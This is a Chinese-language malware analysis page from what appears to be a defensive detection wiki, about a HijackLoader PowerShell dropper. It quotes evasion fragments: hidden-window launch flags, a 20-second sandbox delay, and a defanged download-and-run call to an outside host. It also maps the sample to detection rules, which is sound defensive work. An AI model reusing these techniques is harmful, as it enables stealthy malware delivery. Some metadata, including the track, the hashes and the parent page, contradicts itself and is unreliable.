---
title: "Windows 2026-12 HijackLoader（首次入库家族）延时沙箱规避脚本 script.ps1（Start-Sleep 20 + ProcessStartInfo 无窗派生实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Windows
family: "HijackLoader-PS1"
sha256: 714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402
first_seen: "2026-12-06"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\714dfa736549c813\\714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402.ps1"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["PowerShell self-extracting dropper", "hidden process execution"]
coercion_mechanisms: ["download-and-execute chain", "no in-file coercion"]
evasion_techniques: ["base64-embedded inner script", "20s sleep + hidden window"]
solvable_layers: ["HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# Windows 2026-12 HijackLoader（首次入库家族）延时沙箱规避脚本 script.ps1（Start-Sleep 20 + ProcessStartInfo 无窗派生实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402` |
| **归档 SHA-256（MalwareBazaar）** | `714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402` |
| **原始文件名 / 类型** | `script.ps1` / `ps1`（`2,149` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `HijackLoader-PS1` |
| **首次捕获日期 / 情报标签** | `2026-12-06` / `HIjackLoader, Loader, ps1, SnappyClient` |
| **本地解包实样路径** | [714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402.ps1](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/714dfa736549c813/714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402.ps1) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\714dfa736549c813\714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402.ps1`) |
| **本地原始加密归档路径** | [714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402.zip`) |
| **挂载父页面** | [[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]] |

## 2. 实样深度逆向摘要

2026-12-06 实时捕获的 **全库首例知名模块化加载器 `HijackLoader`（IDAT Loader）** 2.1 KB 入口脚本 `script.ps1`（`714dfa73`）。脚本将内嵌 Base64 二阶段载荷落地为带时间戳 Ticks 的临时脚本 `$env:TEMP\$([DateTime]::Now.Ticks).ps1`（内含 `Start-Sleep -Seconds 20` 延时规避短周期动态沙箱并拉取随机 Ticks `.zip`），随后借助 `.NET Diagnostics.ProcessStartInfo` 设置 **`UseShellExecute=$false` + `CreateNoWindow=$true`** 彻底无闪烁拉起隐藏 PowerShell 投放下游远控/窃密器。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`ps1` / `2,149` 字节
- **文件头魔数**：`0x24663d22`
- 完整 Base64 解码与无窗派生铁证：内层含 `Tls12` + `Start-Sleep -Seconds 20` + `$env:TEMP\$([DateTime]::Now.Ticks).zip`，外层通过 `ProcessStartInfo` 静默无窗派生。

## 4. 真实诱导与攻击链还原

由钓鱼或 ClickFix 触发 `script.ps1` -> 落地随机 Ticks `.ps1` 并用 `CreateNoWindow=$true` 隐藏拉起 -> 休眠 20 秒躲过沙箱 -> 下载解压 `HijackLoader` 模块并注入白进程加载窃密/远控载荷。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 静态命中 Base64 解码写入 `$env:TEMP\*Ticks*.ps1` + `CreateNoWindow=$true` + `-nop -w hidden -ep bypass`；`HSDR` 阻断 `powershell.exe` 派生隐藏子 PowerShell 拉取解压 `%TEMP%\*.zip`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 无 SG：外层为 base64 自解包下载器，无用户可见的点击或密码框诱饵文本。
- **落盘二进制精确校验**：`SHA-256 = 714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/714dfa736549c813/714dfa736549c813ac31dce2bf4e5607fd7d21bfe8920b0be4aa93418b9de402.ps1)

**实证复核摘要**：该样本是两段式 PowerShell 自解包下载器：外层写临时脚本并无窗执行，内层延时 20 秒后从 hxxps://seitinlolelinsa[.]com/setup[.]zip 拉取压缩包并运行。全文 ASCII 可读但关键逻辑位于 base64 内层，证据链需按解码结果改写，SG 无样本内依据。

**本地磁盘实测证据锚点**：
- 2,149 字节 script.ps1（sha256 与 MD 一致）将 base64 内嵌脚本写入 %TEMP%\\<Ticks>.ps1，并以 -nop -w hidden -ep bypass 与 ProcessStartInfo.CreateNoWindow 无窗派生。
- 内嵌脚本解码后含 Start-Sleep -Seconds 20 与 DownloadFile('hxxps://seitinlolelinsa[.]com/setup[.]zip')，随后创建 %USERPROFILE%\\uwafrvqu 目录并 Start-Process 以该目录为工作目录启动可执行程序。

**自查纠偏记录（较旧版报告修正项）**：
- ground_truth urls 为空，MD 所载下载域名仅能从内嵌 base64 解码文本还原
- MD 标注 coercion 为 clickfix-or-lure-script-execution，但样本字节内无 ClickFix 剪贴板话术或点击诱导文本
<!-- CLAUDE_AUDIT_END -->
